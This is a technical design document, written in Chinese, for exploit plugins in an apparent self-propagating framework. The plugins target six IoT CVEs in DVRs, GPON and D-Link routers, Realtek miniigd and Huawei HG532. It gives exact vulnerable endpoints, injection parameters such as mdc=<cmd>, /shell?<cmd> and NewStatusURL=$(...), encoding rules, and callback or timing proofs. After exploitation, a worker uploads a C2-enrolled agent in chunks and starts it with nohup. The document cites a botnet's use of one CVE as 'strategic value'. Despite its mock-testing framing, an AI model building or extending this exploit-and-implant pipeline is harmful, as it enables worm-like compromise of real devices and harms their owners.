# DEEP-IOT-P0-PLUGINS — IoT P0 插件详细设计与 mock 验收方案

> 范围：公开资料核对、Atomic-Lab 仓库静态阅读、插件/Executor/投递技术设计。本文不包含可直接运行的 EXP，不连接任何真实设备；请求示例中的 `<TARGET>`、`<NONCE>`、`<CMD>` 均为占位符，证明命令只使用 `echo <随机标记>`、`sleep <短秒数>` 或受控回调，不写配置、不改固件、不下载持久化组件。所有凭据/口令/回调地址均由操作者侧的 lab profile 提供，本文不复述任何 token、口令或 Digest 响应值。

## 0. 结论先行

### 0.1 P0 总表

| 顺序 | 插件（建议 PluginID） | 设备 / CVE | 默认入口 | 响应中能否直接取回 stdout | 适合作为 worker `Deliver` 入口 | 工程难度 |
|---:|---|---|---|---|---|---|
| 1 | `V-25-tbk-dvr-2024-3721`（保留既有 ID，升级） | TBK DVR-4104 / DVR-4216，CVE-2024-3721 | HTTP，常见 80/8080（公网端口可任意映射）；`POST /device.rsp?opt=sys&cmd=___S_O_S_T_R_E_A_MAX___&mdb=sos&mdc=<cmd>` | **能**。公开 PoC 截图显示 200 响应内含命令输出（目录列表/标记），末尾另有一行 `unknown operator:...` | **能，优先**；kind 建议 `tbk-dvr-http` | 低 |
| 2 | `V-33-mvpower-jaws-2016-20016` | MVPower TV-7104HE / TV-7108HE 等，CVE-2016-20016（JAWS `/shell`） | HTTP 80（按实际 Target.Port，部署可在 8080/81 等）；`GET /shell?<编码后的命令>` | **能**。Metasploit `check` 即用 `echo <随机串>` 并从响应体匹配 | **能，优先**；kind 建议 `mvpower-jaws-http` | 低 |
| 3 | `V-31-gpon-2018-10561-10562` | Dasan GPON 家用路由器及 OEM，CVE-2018-10561（认证绕过）+ CVE-2018-10562（命令注入） | HTTP 8080（部分部署 80）；`POST /GponForm/diag_Form?images/`，随后 `GET /diag.html?images/` | **能**。输出进入 `/tmp` 诊断结果，由 `/diag.html` 的 `diag_result` 返回 | **能**；kind 建议 `gpon-diag-http`，需轮询解析 | 中（两阶段+轮询/编码） |
| 4 | `V-32-dlink-dsl2750b-2016-20017` | D-Link DSL-2750B，CVE-2016-20017 | HTTP 80；`GET /login.cgi?cli=...`，参数进入 `ayecli` | **不能确认**。公开 EXP 用 `wget`/callback 外带，未显示 stdout 回显 | 默认**不宜**；需 callback-output Executor | 探测低；盲打/投递中高 |
| 5 | `V-30-realtek-miniigd-2014-8361` | Realtek SDK miniigd（多厂商路由器/摄像头），CVE-2014-8361 | HTTP over TCP **52869**；`POST /wanipcn.xml?service=WANIPConn1`，SOAP `NewInternalClient` | **不能**。公开 Metasploit 模块明确为 blind OS command injection | 默认**不宜**；需 callback-output Executor，并清理临时 NAT 映射 | 中高 |
| 6 | `V-29-huawei-hg532-2017-17215` | Huawei HG532 / 部分定制固件，CVE-2017-17215 | HTTP-style SOAP over TCP **37215**；`POST /ctrlt/DeviceUpgrade_1` | **不能**。执行是 blind；公开实证可观察响应时延或回连，不能直接拿 stdout | 默认**不宜**；仅 timing 证明只能返回非投递 Executor | 中高（固件变体、Digest、盲执行） |

### 0.2 核对后必须纠正的六个点

1. **TBK 的 `cmd` 魔数不是 `__RUx...`。** NVD/CVE 记录、公开 PoC、ARMO/SecPod 报告和 PoC 截图一致指向 **`___S_O_S_T_R_E_A_MAX___`**（`S_O_S_T_R_E_A_MAX` 两侧各三个下划线）。没有找到可靠公开来源支持 `cmd=__RUx...`；不要把它作为兼容分支盲猜。截图还确认它是 **POST + 空 body + 全在 query 中**，并带 `Cookie: uid=1`；`README` 的 curl 未写 `-X POST` 容易误导。
2. **Realtek CVE-2014-8361 的规范端口是 TCP 52869，不是 4755。** Metasploit 模块 `Opt::RPORT(52869)`、ZDI-15-155、EDB-37169 与 SANS 端口页一致。4755 的公开服务名是 IANA 的 `gre-udp-dtls`，与 miniigd 无可靠关联；P0 只把 52869 写入元数据，Target.Port 可由操作者显式覆盖。
3. **GPON 的查询后缀是 `?images` / `?images/`，不是 `?XForm=1`。** EDB-44576 与 Ostorlab 使用 `/GponForm/diag_Form?images/`；CVE-2018-10561 文本还列出 `/GponForm/diag_FORM?images/` 的大小写变体。`XForm` 是页面里的 `<form id="XForm" name="XForm">`，不是该利用的查询参数。P0 主路径用 `diag_Form?images/`，可加 `diag_FORM?images/` 兼容尝试，不发送 `XForm=1`。
4. **D-Link DSL-2750B CVE-2016-20017 不是 ping 参数注入。** 公开 Full Disclosure、Metasploit、EDB-44760 均指向 `/login.cgi` 的 **`cli`** 参数被传入 `ayecli`；逻辑形态是 `multilingual show';<命令>'$`，不是 `ping` 参数。规范默认端口是 HTTP 80，固件 1.01–1.03 在 Metasploit 中为确定受影响区间；NVD/CNA 写“before 1.05”。1.04 应只作低置信候选，最终必须由 Exploit 证明。
5. **Huawei HG532 存在两条不同的公开实现线，不能把 401 当作“不支持”。** EDB-43414 使用 `urn:schemas-upnp-org:service:WANPPPConnection:1`、`NewStatusURL`/`NewDownloadURL`，并带 `dslf-config` 的 Digest 认证；公开实证（HG532e，固件 V100R001C176B011）显示该型号真实 URN 是 `urn:www-huawei-com:service:DeviceUpgrade:1`，且旧的固定 `dslf-config` Digest 才被 SOAP dispatcher 接受。二者应在插件里作为 **显式 profile**，不能把 CNA 的“authenticated”写成无条件未授权，也不能假设所有 HG532 都能无认证打穿。
6. **“架构存在”不等于“能投 Agent”。** 仓库当前 `bin/` 与 `artifacts/` 中只有 amd64 Linux agent（全量约 12.7 MB、core 约 7.8 MB）；`build-all.ps1 -Matrix` 只是源码里的构建能力，且 MIPS 仅能构建 `atomiccore` 精简版。裸启动 `nohup <artifact>` 要求 C2 地址、enrollment、SPKI pin 已编进二进制；普通 `build-all.ps1` 产物不满足该条件。老 HG532e（Linux 2.6.21.5、32 MB RAM、4 MB flash）等目标即使协议层 RCE 成功，也不应默认投递 Go agent。

### 0.3 最值得先做的两个

- **第 1：升级 `V-25-tbk-dvr-2024-3721`。** 现有指纹/候选代码可直接复用；公开截图证明 stdout 在 200 响应中，Executor 可以完整实现 `Run`（标记包裹）与 `Upload`（分块），因此能做真正的 `Exploit → Executor → worker Deliver → 失败清理` 闭环。CVE-2024-3721 在 2025–2026 的 RondoDox/Nexcorium 活动里是主入口之一，战略价值最高。难度：**低**（框架就绪后约 1 人日量级）。
- **第 2：MVPower / JAWS CVE-2016-20016。** 协议最简单：单 GET、命令全量百分号编码、响应体直接回显。它最适合作为通用 IoT HTTP Executor 的第一个端到端验收夹具，能最早暴露 `Run` 标记解析、分块 `Upload`、`sha256sum --`、`nohup` 和投递白名单的实际问题。历史在野面大。难度：**低**（约 0.5–1 人日）。

GPON 是紧随其后的第三：战略价值不低于前两者（KEV、长期在野、单链两 CVE），但需要认证绕过基线、两阶段请求、`diag.html` 轮询与 JavaScript 字符串解码，建议作为中等难度的第三个落地项。

---

## 1. 仓库现状：能复用什么、缺什么

### 1.1 插件接口与真实语义

静态证据：

- [`VulnMeta` / `Fingerprint` / `CheckResult` / `Executor` / `ExploitResult` / `PayloadSpec`](../internal/propagation/exploit/types.go#L37-L132)：`Check` 注释要求 **non-destructive and repeatable**；`Exploit` 只能在前置检查与任务允许时调用；`ExploitResult.Executor` 是 `json:"-"`，不直接进报告。
- [`Registry.Enumerate` / `runOne`](../internal/propagation/exploit/enumerator.go#L41-L187)：顺序为 `Fingerprint → Check`；只有 `check.Vulnerable == true` 才可能进入 `Exploit`；`EnableExploit=false` 时状态止于 `vulnerable`；Exploit 重试由 `MaxExploitAttempts` 控制，默认 1。
- [`processJob` / `runExploitJob`](../cmd/propagator-worker/main.go#L289-L410) 与 [`runExploitJob` 后半](../cmd/propagator-worker/main.go#L510-L654)：worker 在进入枚举前只选定 **一个** `artifact`；`PayloadSpec` 来自 job 的 `CallbackListen` / `CallbackAdvertiseHost` / `CallbackTimeoutSec` / `PayloadOptions`。
- [`deliverySupportedKind`](../cmd/propagator-worker/main.go#L470-L476)：当前白名单为 `ssh/telnet/shellshock-http/apache-cgi-http/struts2-ognl-http/drupalgeddon2-http/docker-exec/conn-shell/redis-lua-rce/webmin-cve-2019-15107/vsftpd-backdoor`。新 IoT Executor kind 不在白名单时，worker 只把资产标为 `exploited`，不会投递。
- [`Deliver`](../internal/propagation/artifact.go#L90-L149)：`Upload(ctx, reader, path, 0700)` → `Run("sha256sum -- '<path>'")` 并要求 stdout 的第一个字段是 64 位十六进制摘要 → `Run("nohup '<path>' >/dev/null 2>&1 & echo $!")`；上传、校验、启动任一步失败只清理它上传的 `remotePath`。
- [`DLinkDIR823XPlugin`](../internal/propagation/exploit/dlink_dir823x.go#L114-L162) 与 [`TBKDVRPlugin`](../internal/propagation/exploit/tbk_dvr.go#L143-L197)：当前 Check 都永远 `Vulnerable=false`，只在 Evidence 里写 `candidate`；Exploit 零网络 I/O，返回 `ErrorClass="check_only"`。测试分别断言所有请求均为 GET、无注入参数、Exploit 不增加请求数（[`tbk_dvr_test.go`](../internal/propagation/exploit/tbk_dvr_test.go#L58-L85)、[`dlink_dir823x_test.go`](../internal/propagation/exploit/dlink_dir823x_test.go#L66-L92)）。

### 1.2 关键缺口

| 缺口 | 影响 | 设计对策 |
|---|---|---|
| `CheckResult` 只有 `Vulnerable bool`，没有“被动确认是可利用候选”的字段 | 若 Check 严格遵守只读、不发送注入，永远过不了枚举器的 `Vulnerable` 门；若把主动 `echo` 放进 Check，则 `-CheckOnly` 也会执行命令 | 增加 `Candidate bool` 与证明级别；`EnableExploit=true` 时允许对 candidate 调 Exploit，默认 check-only 仍零注入 |
| 没有通用 IoT HTTP/SOAP 请求层 | 6 个 P0 的重试、限长、超时、编码、重定向安全会各写一遍 | 新增内部 `iotProbe` / `iotExecutor` 基元，复用 `targetScopedClient`、`readLimitedBody`、`shellQuote` 风格；每个插件只提供 profile 与解析器 |
| 新 Executor kind 不在白名单 | Exploit 成功也不投递 | direct-output 插件实现并通过 mock 验收后再逐个加入白名单；blind Executor 不加入 |
| `Deliver` 假定完整 stdout、`sha256sum --`、`nohup` 均可用 | BusyBox 缺 applet、查询长度受限、MIPS 内存不足时会误报 `delivery_failed` | 插件在 Exploit 后做只读 runtime preflight；worker 增加 `DeliveryReady`/`DeliveryProfile` 判断，缺工具时保留 `exploited` 而不尝试上传 |
| 一个 job 只选一个 artifact，且先于插件执行 | 无法按目标 ARM/MIPS 架构选择；MIPS softfloat/core 与 ARM full 混投必失败 | job 接受签名 artifact 集合；Executor 暴露只读 `Runtime`；worker 精确匹配后投递，缺匹配则不投 |
| agent 裸启动需要编译期 bootstrap | 上传成功也可能因空 C2/pin 直接退出 | 变体必须用 `build-bootstrapped-agent.ps1`（并补 `atomiccore` 支持）生成、签名、入库；不要把明文 enrollment token 写进报告或日志 |

### 1.3 建议的最小框架改造

```go
// types.go（示意，不改变既有插件字段语义）
type CheckResult struct {
    Vulnerable bool    `json:"vulnerable"`
    Candidate  bool    `json:"candidate,omitempty"` // 被动确认有可利用入口，但未执行证明命令
    Proof      string  `json:"proof,omitempty"`     // none | fingerprint | auth_bypass | safe_echo | callback | readback
    Evidence   string  `json:"evidence,omitempty"`
    Confidence float64 `json:"confidence"`
}

// 可选能力：Executor 告诉 worker 目标运行时信息，不参与命令执行
type TargetRuntime struct {
    GOOS, GOARCH          string
    GOARM, GOMIPS, Endian string
    Kernel, LibC          string
    KernelVersion         string
    Profile               string // full | core
    FreeTmpBytes          int64
    Tools                 map[string]bool // sha256sum/nohup/base64/uname...
    Confidence            float64
    Evidence              []string
}
type RuntimeAwareExecutor interface {
    Runtime() TargetRuntime // 必须来自只读探测；不得修改目标
}
```

枚举器改动的核心逻辑（伪代码）：

```go
// check-only 默认：只信安全证明；candidate 只记录，不升级为漏洞
if !check.Vulnerable && !check.Candidate {
    f.Status = "not_vulnerable"; return f
}
if !spec.EnableExploit {
    if check.Vulnerable { f.Status = "vulnerable" } else { f.Status = "candidate" }
    return f
}
// 显式启用 Exploit：Candidate 或 Vulnerable 都可进入主动证明；
// 但 ExploitResult.Success 只能由本次随机标记/回调/读回证明，不能以 HTTP 200 代替
```

兼容性：现有 17 个插件中凡 `Vulnerable=true` 的行为保持不变；worker 的 `FindingReport.CheckStatus` 增加 `candidate` 映射，汇总状态仍以 Exploit 的真实结果为准。**不要**把 candidate 写入“已确认漏洞”统计或报告成果区。

---

## 2. 通用设计契约

### 2.1 Fingerprint / Check / Exploit 的边界

| 阶段 | 默认是否执行 | 网络副作用 | 允许的内容 | 不允许 |
|---|---|---|---|---|
| `Fingerprint` | 总是 | 只读 GET/HEAD | 根页、静态 JS/CSS、设备描述、Server/标题/固件串 | 登录尝试、默认口令、SOAP 写动作、任何注入元字符 |
| `Check` | 总是（含 `-CheckOnly`） | 只读 GET/HEAD、可重复 | 版本/型号、静态路由存在性、认证挑战基线、只读 bypass 页比较；命中只置 `Candidate=true` | `POST` 到命令处理、`echo/sleep`、文件/配置写入、回调 |
| `Exploit` | 仅 `EnableExploit=true` 且 Check 为 `Vulnerable` 或 `Candidate` | 受限主动请求 | 单次无害随机标记 `echo <NONCE>`、短 `sleep`、受控 callback；严格超时/限长 | 未验证就 Success；读改配置；刷写固件；批量爆破；持久化 |
| `Cleanup` | 失败/结束时 | 仅清理自己创建的对象 | 删除精确临时文件、删除探测时创建但已记录的临时 NAT 映射 | `rm -rf`、通配符删除、清空 `/tmp`、重启/恢复出厂 |

### 2.2 随机标记与防重放

- 每次 Check/Exploit/Run 生成新标记：`ATOMIC_<插件短名>_<16 hex>`，使用 `crypto/rand`；不得用时间戳单独做标记。
- 证明必须绑定 **本次请求的随机标记**；不能把上一次响应、静态示例串、`HUAWEIUPNP` 默认串或任意 200 页面当作成功。
- 响应读取上限：Fingerprint 64 KiB，证明/命令输出不超过 64 KiB（GPON `diag_result` 可能截断，单独 32 KiB 上限）；超长时保留截断标记并返回 `output_truncated`，不无限读。
- 所有请求受 `context` 与单阶段超时约束；主动证明默认 3–5 s，轮询默认 5 s 总预算、200 ms 间隔；`CallbackTimeout` 由 job 给定并设上限。

### 2.3 命令构造与编码约定

本设计不把任意用户字符串直接拼进 shell。统一写 `encodeForSurface(surface, payload)`，每个插件只允许固定的命令模板与安全的参数编码：

| 场景 | 构造规则 | 必须避免 |
|---|---|---|
| XML 文本节点（Huawei/Realtek） | 先构造纯文本证明值，再进行 XML 转义（`&`→`&amp;`、`<`→`&lt;`、`>`→`&gt;`，双引号按属性/文本需要处理）；若目标是 XML 解析后再送 shell，以 mock 断言实际解析值 | 用字符串替换假转义；把 URL 的 `&` 原样放进 XML；在文本里插入 `]]>` |
| URL query/form（GPON/D-Link/MVPower/TBK） | RFC 3986 百分号编码；空格 `%20`（GPON/D-Link/TBK 用 `%20`，不依赖 `+`）；`%` 大写；GPON 表单只需 `application/x-www-form-urlencoded`；TBK/D-Link 构造 `RawQuery` 后禁止再经 `url.Values.Encode()` 二次编码 | `QueryEscape` 后再拼接导致双重编码；D-Link 末尾字面 `$` 被编码成 `%24`；TBK `mdc` 未编码 `&`/`;`/空格 |
| HTTP 头（若 P1 HNAP） | 只允许可打印 ASCII；禁止 CR/LF；对 `/` 使用已公开的无斜杠等价写法 | 请求头注入；超长头导致网关截断 |
| Shell 输出的通用包裹 | `Run(cmd)` 仅在 direct-output 通道中包随机 begin/end 标记，并捕获 `$?`；解析只取标记之间内容 | 把设备页面的 HTML/JS 全部当 stdout；标记出现在回显命令里被误判（必须用开始/结束成对边界且验证顺序） |

通用 Executor 形状（设计伪代码，不是完整实现）：

```go
type CommandTransport interface {
    // send 把一个已由插件模板包装的“低风险命令字符串”送到目标，仅返回原始响应
    send(ctx context.Context, command string) (raw string, httpStatus int, err error)
}

type HTTPShellExecutor struct {
    mu      sync.Mutex
    kind    string
    t       Target
    tr      CommandTransport
    decode  func(raw string) (stdout string, exitCode int, err error)
    maxRaw  int64 // 建议默认 2 MiB，P0 mock 可设为 4 KiB
    closed  bool
}

func (e *HTTPShellExecutor) Run(ctx context.Context, cmd string, timeout time.Duration) (string, int, error) {
    // 1) 拒绝空命令、超长命令、关闭状态
    // 2) 新随机 begin/end；命令模板：echo BEGIN; (cmd) 2>&1; echo END:$?
    // 3) tr.send；核对本次 begin 先出现、end 后出现、退出码可解析
    // 4) 返回标记之间的文本与退出码；网络/解析失败返回非 nil error，不返回假成功
}

func (e *HTTPShellExecutor) Upload(ctx context.Context, r io.Reader, remotePath string, mode fs.FileMode) error {
    // 1) remotePath 必须是绝对路径且前缀在允许列表（/tmp/.atomic-*、/var/tmp/.atomic-*）；mode 只允许 0700/0755
    // 2) 限长读取；写 <remotePath>.part-<nonce>，按 256–512 原始字节分块
    // 3) 每块独立 base64，经 Run("printf '%s' 'B64' | base64 -d >> 'part'") 追加；每块核对退出码
    // 4) 全部成功后 chmod + mv 到 remotePath；任意错误只删除自己创建的 part/remotePath
}
```

**分块 `Upload` 的原因**：现有 Shellshock/Apache Executor 把完整 base64 拼进一条命令（上限 4 MiB），对 query 长度受限、单线程 SOAP、或只有 64–512 KiB 可用 tmpfs 的 IoT 不适用。分块每块独立解码后追加，既避免单请求过长，也能精确报告失败块号。**限制**：BusyBox 必须有 `base64 -d`（或先探测 `base64 -D`），否则返回 `base64_unsupported`，不尝试写半截文件。

### 2.4 worker `Deliver` 的真实门槛

`Deliver` 不是“上传成功就算完成”，它要求 Executor 同时满足：

1. `Upload` 能写目标路径并设可执行位；
2. `Run("sha256sum -- '<path>'")` 的 stdout 第一字段是真实摘要；因此 Executor 必须能返回 stdout，或通过回调通道把 stdout 带回；
3. 目标有 **可执行的 `sha256sum`、`nohup`、`base64`**；许多 BusyBox 构建裁剪了 `sha256sum`/`nohup`，或 `sha256sum` 不接受 `--`；
4. 目标内核/CPU/浮点 ABI 与 artifact 严格匹配；
5. `/tmp`（或所选 `RemotePath` 所在 tmpfs）能同时容纳 agent 全量、base64/分块暂存与运行时内存；
6. artifact 已用 bootstrap 参数构建，能在裸启动时自行注册到 C2（[`cmd/agent/main.go`](../cmd/agent/main.go#L19-L31)）。

建议在 worker 中新增可选接口，而不是在 `Deliver` 里猜：

```go
type DeliveryReadiness interface {
    // 只读探测；Ready=false 时 worker 保留 exploited，不调用 Deliver
    DeliveryReady(ctx context.Context, artifact Artifact) (ready bool, profile TargetRuntime, reason string)
}
```

只有 `ExploitResult.Success == true`、`Executor != nil`、`Kind` 在白名单、`DeliveryReady` 为真、且架构匹配时，才 `Deliver`。否则：

- RCE 已证明但缺工具/架构不匹配 → 状态 `exploited`，证据写清 `executor kind ... not deliverable: ...`；不要写 `delivered`。
- 上传后校验/启动失败 → 维持现有 `exploit_delivery_failed` 语义，清理已上传路径。

### 2.5 公共错误分类

建议所有 P0 插件统一把 `ExploitResult.ErrorClass` 限定在以下稳定枚举（Check 阶段的 Go error 仍由枚举器标为 `error`）：

| 类别 | 含义 |
|---|---|
| `not_candidate` / `fingerprint_mismatch` | 型号/版本/静态路由不满足，不进入主动阶段 |
| `auth_required` | 收到 401/403 且未配置允许的旧式 profile；不自动尝试口令 |
| `soap_fault` / `protocol_error` | HTTP/XML/UPnP 响应不符合目标协议，如 500 Invalid Action |
| `no_execution_signal` | 主动证明发出但本次标记未出现/未回调/时延不满足 |
| `output_truncated` | 看到开始标记但未看到结束标记/响应限长截断 |
| `callback_listen` / `callback_address` / `callback_timeout` | 回调监听、advertise 地址或等待失败 |
| `unsupported_upload` / `upload_too_large` / `upload_chunk_failed` | 目标缺 base64、超限、某块失败 |
| `executor_closed` | 已 Close 或底层连接失效 |
| `cancelled` | `ctx` 取消/超时 |
| `blind_executor_no_delivery` | 仅 one-way 证明成功，当前没有 stdout 通道（建议 `Success=true`+非白名单 Executor，或 `Success=true`+nil Executor，报告为 `exploited` 而非 `failed`） |

---

## 3. P0 插件逐项设计

### 3.1 `V-29-huawei-hg532-2017-17215` — Huawei HG532

#### 3.1.1 元数据建议

| 字段 | 建议值 |
|---|---|
| PluginID / CVE | `V-29-huawei-hg532-2017-17215` / `CVE-2017-17215` |
| Title | `Huawei HG532 DeviceUpgrade SOAP command injection (variant-aware)` |
| Component | Huawei HG532 family / customized firmware；真实 CVE 记录仅写 “some customized versions” |
| Ports / Protocols | `[37215]` / `["http"]`（SOAP over HTTP-style TCP，不扫 UDP 1900 作为利用入口） |
| RequiredAccess | 元数据保留 `authenticated`（CNA 原文），AffectedHint 明确：公开 PoC 使用固定 `dslf-config` Digest，部分暴露实例可无认证或静态 Digest 通过；不是无条件 preauth |
| Reliability / Noise / DestructiveRisk | `medium` / `medium` / `medium`（会触发升级 handler、单线程 daemon 可被阻塞；仅证明时不刷写固件） |
| NeedsCallback / NeedsOutbound | 证明默认 `true`（callback）或 timing 模式；由 `PayloadSpec` 决定 |
| ExploitComplexity | `moderate`（固件变体、Digest、盲输出） |

**公开依据**：CVE CNA 记录写端口 37215、authenticated attacker（[CVE-2017-17215](https://cveawg.mitre.org/api/cve/CVE-2017-17215)）；Check Point 记录在野大规模利用及 `NewStatusURL`/`NewDownloadURL` 的 `$()` 注入（[Check Point](https://research.checkpoint.com/2017/good-zero-day-skiddie/)）；EDB-43414 公开请求/认证形态；HG532e 实证补全真实 URN 与 blind exec（[hg532e-root-shell](https://github.com/bsiamer/hg532e-root-shell)）。

#### 3.1.2 Fingerprint（只读）

只发 GET，不发 SOAP body、不带 Authorization/Cookie：

1. `GET / HTTP/1.1` 到 `http://<TARGET>:37215/`，限长 64 KiB，禁止跨 host/port 重定向（复用 `targetScopedClient`）。
2. 可选只读 `GET /ctrlt/DeviceUpgrade_1`（无 body、无 auth），仅用于捕获挑战/路由存在性；不要 POST。

证据采集与判定：

- 强信号：`401` + `WWW-Authenticate: Digest realm="HuaweiHomeGateway"`；或响应体出现 `HuaweiHomeGateway` / `HG532` / `DeviceUpgrade` / `ctrlt` 且状态非 404。
- 中信号：37215 返回 HTML/XML 且 `Server` 含 Huawei 相关字样，但无上述强标识。
- 低信号：只有端口开放，任何 HTTP 响应都无型号/服务标识。

`Fingerprint.Product` 建议：仅强/中信号时写 `"Huawei HG532 UPnP/TR-064 candidate"`；`Extra` 记录 `status`、`realm`、`endpoint_hint`（`/ctrlt/DeviceUpgrade_1`）、`body_truncated`。置信度：强 0.8–0.9，中 0.55，低 0.2；低信号不得进入 candidate。

#### 3.1.3 Check（严格只读）

- 前置：`fp` 必须是中/强信号，否则 `Vulnerable=false, Candidate=false`。
- 若 Fingerprint 阶段已拿到 401 challenge 或 endpoint 非 404，**Check 不再发送任何新请求**，直接返回 `Candidate=true`、`Vulnerable=false`、`Proof="fingerprint"`，Evidence 写明“候选：UPnP/TR-064 DeviceUpgrade 暴露；未执行命令，未验证固件变体”。
- 若 Fingerprint 只采到根页、未确认 endpoint，可补一次 `GET /ctrlt/DeviceUpgrade_1`；仅按状态码/挑战/响应标识判定 candidate。
- 不在 Check 里尝试 `dslf-config`、不生成 Digest、不发 `$(`、反引号、分号、`NewStatusURL`、`NewDownloadURL`。

#### 3.1.4 Exploit（仅显式启用）

1. 重新确认 `fp`/Target 是 37215 HTTP；若 `PayloadSpec` 无回调且未显式允许 timing profile，返回 `Success=false, ErrorClass="callback_required"`（或升级前约定 `timing_allowed` 选项）。
2. 选择 profile（建议 `Options["hg532_profile"]`，默认 `auto` 只做只读指纹匹配，不爆破）：
   - `public-wanppp`：CVE 公开 PoC 形态，service namespace `urn:schemas-upnp-org:service:WANPPPConnection:1`，`u:Upgrade` 内 `NewStatusURL` / `NewDownloadURL`。
   - `huawei-native`：真实 HG532e 形态，`urn:www-huawei-com:service:DeviceUpgrade:1`，SOAPAction 为 `"<URN>#Upgrade"`。
   - 认证 profile：`none`（无 Authorization）或 `legacy-dslf-digest`（由操作者/受控凭据包提供可复现 Digest；插件源码不硬编码响应值，也不尝试字典）。
3. **证明命令（仅无害效果）**：
   - callback 模式：生成一次性 `<NONCE>` 与回调路由 `http://<ADVERTISE>:<PORT>/<NONCE>`；在 `NewStatusURL` 注入受控命令，使目标对回调地址发起一次 GET（工具选择必须由 profile 的只读能力探测或显式选项决定；不保证所有固件有 `wget`/`nc`）。
   - timing 模式（仅 lab/显式允许）：`NewStatusURL=$(sleep <short>)`，`NewDownloadURL=$(echo <NONCE>)`；对同一路径先测一次无注入基线，再测注入后的响应时延，差异需超过配置阈值且重复一次；`sleep` 不超过 2–3 秒，避免阻塞单线程 UPnP daemon。
   - 不把真实固件 URL、`/tmp` 下载路径或持久化命令放进 `NewDownloadURL`；只用无害 echo/短 sleep/回调。
4. 组装 XML：字段名严格为 `NewStatusURL`、`NewDownloadURL`；大小写敏感；文本节点 XML 转义。请求头：
   - `Content-Type: text/xml; charset="utf-8"`（native profile 可带 `SOAPAction: "<SERVICE_URN>#Upgrade"`；public profile 按 EDB 形态可为空/可选，profile 固化，不每次随机试错）。
   - 认证 profile 决定是否带 `Authorization: Digest ...`；401 且未配置 profile → `auth_required`，不重试猜测。
   - 响应状态：native 期望 200 且 body 含 `UpgradeResponse`；500 + UPnP fault（如 errorCode 401/Invalid Action）→ `soap_fault`，证明失败。
5. 成功判定：必须观察到本次 `<NONCE>` 的回调，或计时两轮均达阈值；HTTP 200 本身不算成功。成功后：
   - callback 模式若能把命令 stdout 带回（例如目标可向回调服务器 POST/GET 回传）→ 可返回 `httpx`-like 可投递 Executor；
   - timing 模式或单向 callback → 返回 `Success=true` + `HG532OneWayExecutor`（kind `huawei-hg532-blind`，**不在白名单**），或 `Executor=nil`；worker 记 `exploited`，不投递。

#### 3.1.5 注入语法与参数化注意

- 两个 XML 字段都被传给固件的 `upg` 包装命令并进入 `system()`；公开 PoC 用 `$(...)` 命令替换，`NewDownloadURL` 常用 `$(echo HUAWEIUPNP)`。
- 证明值只能由固定模板生成，例如：
  - `NewStatusURL` 文本：`$(sleep <SECONDS>)` 或回调模板；
  - `NewDownloadURL` 文本：`$(echo <NONCE>)`。
- 若命令里必须出现 `&`、`<`、`>`，先按 XML 转义再发送；不能直接插原始 `&`。
- 单次命令只做一件事；不要用 `;` 串联多个副作用；不要前台长时间命令（实证显示前台阻塞会卡住 UPnP daemon 直到重启）。
- `PayloadSpec.Options` 只允许白名单键：`hg532_profile`、`auth_profile`、`probe_mode=timing|callback`、`probe_seconds`（1–3）；禁止把任意 `cmd` 从 job 透传到 XML。

#### 3.1.6 Executor、投递与限制

- `HG532OneWayExecutor` 可以封装“每次 Run 发一条 SOAP 注入命令”，但 `Run` 无 stdout、退出码不可知，只能用于盲执行器；`Upload` 在无读回通道时返回 `delivery_unsupported`。`Kind` 不加入 `deliverySupportedKind`。
- 要真正投递，必须引入 callback-output 通道：`Run` 把命令 stdout 通过一次性回调请求带回，插件用 `PayloadSpec.CallbackListen` 启动本地监听并核对 nonce；只有 `Run("echo <NONCE>")` 经回调返回成功、且 `sha256sum` 输出也可回传时，才返回支持 `Executor` 完整契约的 `CallbackHTTPShellExecutor`。这是第二阶段可选工作，不应在 P0 第一版承诺。
- 即使协议可投递，HG532e 类设备 `Linux 2.6.21.5 / 32 MB RAM / 4 MB flash`，无 `nohup/wget/nc`（实证报告）；Go agent 不可行。见第 5 节。

#### 3.1.7 Cleanup

- timing 证明：无文件/配置变更，无需清理；等待 daemon 恢复，后续请求超时则直接结束。
- callback 证明：只关闭自己创建的 listener；若 callback 模板在 `/tmp` 写了唯一命名的临时文件，成功后用受控删除命令删除精确路径（失败不重试风暴）；绝不删 `/var` 或系统文件。
- 不调用固件升级、不写 `mnt`/`mtd`、不重启。

#### 3.1.8 Mock 与测试

Mock server（`httptest.NewServer` 或 Python `http.server`，仅回环）：

- `GET /`：可选返回 401 + `WWW-Authenticate: Digest realm="HuaweiHomeGateway", nonce="MOCK"`；或普通 404 根页 + `/ctrlt/DeviceUpgrade_1?` 需要按场景开启。
- `GET /ctrlt/DeviceUpgrade_1`：返回 401 challenge 或 405，记录请求；不得执行 SOAP。
- `POST /ctrlt/DeviceUpgrade_1`：仅解析 XML（Go `encoding/xml`），检查 `Content-Type` 含 `text/xml`、profile 的 namespace/字段名、认证 profile；不提 shell、不 `exec`。若 `NewStatusURL` 是受控 `sleep <n>`，mock handler 使用可注入时钟/短缩放延迟；若为 callback 模板，mock **只**从受控模板解析出预登记回调 URL 并向该 `127.0.0.1` listener 发一次 HTTP GET（或由测试直接断言收到字段），不解析任意 URL。
- 负例：错误 namespace → 500 SOAP fault；401 无 auth → `auth_required`；慢响应超时；超长 body；跨端口重定向不跟随。

测试用例：

1. `Fingerprint` 识别 401 realm + HG532 marker；普通 nginx 404 不 candidate。
2. `Check` 在 candidate 时 `Vulnerable=false, Candidate=true`；日志中所有请求方法为 GET、无 `$(`、反引号、分号、`NewStatusURL`；**Exploit 未被调用**（`EnableExploit=false`）。
3. `EnableExploit=true` + mock `public-wanppp` + timing：证明成功，`Success=true`；`Executor.Kind()` 非白名单时为 `exploited`，不调用 `Deliver`。
4. native profile：解析 `urn:www-huawei-com:service:DeviceUpgrade:1` 和 `#Upgrade`；错误 URN mock 返回 `soap_fault`。
5. 401 且未配置 `legacy-dslf-digest` → `auth_required`；配置后 mock 接受，证明成功（测试配置里只放假凭据，不放真实 token）。
6. 标记不匹配/旧标记重放 → `no_execution_signal`；超时/取消 → `cancelled` 或错误。
7. callback 模式：listener 收到本次 nonce 才成功；未收到 → `callback_timeout`。
8. 限长/畸形 XML/跨 host:port 重定向均不误判；`Close` 后 `Run/Upload` 返回 `executor_closed`。

---

### 3.2 `V-30-realtek-miniigd-2014-8361` — Realtek SDK miniigd

#### 3.2.1 元数据建议

| 字段 | 建议值 |
|---|---|
| PluginID / CVE | `V-30-realtek-miniigd-2014-8361` / `CVE-2014-8361` |
| Title | `Realtek SDK miniigd UPnP SOAP NewInternalClient command injection` |
| Component | Realtek SDK miniigd daemon（多厂商路由器/摄像头等） |
